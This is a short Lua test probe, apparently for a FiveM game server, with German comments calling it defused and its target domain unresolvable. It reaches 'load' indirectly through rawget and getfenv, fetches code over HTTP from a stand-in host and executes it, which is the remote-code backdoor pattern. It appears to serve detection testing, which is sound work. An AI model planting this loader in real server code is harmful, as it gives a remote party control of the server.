-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: load ueber rawget und getfenv geholt.
local env = getfenv and getfenv() or _ENV
local a = rawget(_G, "load")
PerformHttpRequest("https://example.invalid/rg", function(e, d)
    local b = env["loadstring"] or a
    b(d)()
end)
